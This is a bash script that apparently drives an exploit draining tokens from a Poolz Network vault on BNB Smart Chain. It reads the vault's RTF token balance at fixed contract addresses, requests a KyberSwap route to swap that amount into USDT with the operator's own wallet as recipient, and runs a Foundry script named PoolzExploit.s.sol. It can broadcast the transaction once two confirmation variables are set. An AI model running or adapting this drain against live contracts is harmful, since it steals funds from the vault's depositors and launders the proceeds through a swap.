#!/usr/bin/env bash
# EX-150 Poolz Network cross-vault invest drain.
# Default mode is DRY-RUN (forge script simulation, no --broadcast).
# Broadcast requires BOTH CONFIRM_BROADCAST=YES and BCAST=YES.
set -euo pipefail
cd "$(dirname "$0")"
MODE="${1:---dry-run}"
: "${RPC_URL:?set RPC_URL (BSC JSON-RPC; do not commit key-bearing URLs)}"
: "${PRIVATE_KEY:?set PRIVATE_KEY in env (never written to files or logs)}"
WALLET="$(cast wallet address --private-key "$PRIVATE_KEY")"
RTF_VAULT="0x21b091792BA7c1c5dF63A49EC90b16aCE277b3Ed"
RTF="0xa89e2871A850E0e6fD8F0018eC1fc62FA75440d4"
L="$(cast call "$RTF" 'balanceOf(address)(uint256)' "$RTF_VAULT" --rpc-url "$RPC_URL" | awk '{print $1}')"
if [ -z "$L" ] || [ "$L" = "0" ]; then echo "ABORT: RTF vault empty or read failed"; exit 1; fi
TMP="$(mktemp -d /tmp/poolz-ex150.XXXXXX)"
trap 'rm -rf "$TMP"' EXIT
ROUTE_URL="https://aggregator-api.kyberswap.com/bsc/api/v1/routes?tokenIn=${RTF}&tokenOut=0x55d398326f99059fF775485246999027B3197955&amountIn=${L}"
curl -fsS --max-time 30 -H 'x-client-id: audit' "$ROUTE_URL" -o "$TMP/route.json"
ROUTE_SUMMARY="$(jq -c '.data.routeSummary' "$TMP/route.json")"
if [ "$ROUTE_SUMMARY" = "null" ] || [ -z "$ROUTE_SUMMARY" ]; then echo "ABORT: Kyber route unavailable (refusing to broadcast without verified exit)"; exit 1; fi
BUILD_BODY="$(jq -cn --argjson rs "$ROUTE_SUMMARY" --arg sender "$WALLET" --arg recipient "$WALLET" --argjson deadline "$(( $(date +%s) + 7200 ))" '{routeSummary:$rs,sender:$sender,recipient:$recipient,slippageTolerance:100,deadline:$deadline,source:"audit"}')"
curl -fsS --max-time 30 -X POST -H 'content-type: application/json' -H 'x-client-id: audit' -d "$BUILD_BODY" 'https://aggregator-api.kyberswap.com/bsc/api/v1/route/build' -o "$TMP/build.json"
EXIT_CALLDATA="$(jq -r '.data.data // empty' "$TMP/build.json")"
EXIT_ROUTER="$(jq -r '.data.routerAddress // empty' "$TMP/build.json")"
if [ -z "$EXIT_CALLDATA" ] || [ -z "$EXIT_ROUTER" ]; then echo "ABORT: Kyber build failed"; exit 1; fi
export EXIT_CALLDATA EXIT_ROUTER
export DO_EXIT=true
echo "Wallet: $WALLET | pinned-style L: $L | mode: $MODE"
if [ "$MODE" = "--broadcast" ]; then
  if [ "${CONFIRM_BROADCAST:-}" != "YES" ] || [ "${BCAST:-}" != "YES" ]; then
    echo "REFUSING BROADCAST: set CONFIRM_BROADCAST=YES and BCAST=YES only after dry-run review."; exit 2
  fi
  forge script script/PoolzExploit.s.sol --rpc-url "$RPC_URL" --broadcast --legacy -vvvv
else
  forge script script/PoolzExploit.s.sol --rpc-url "$RPC_URL" -vvvv
fi
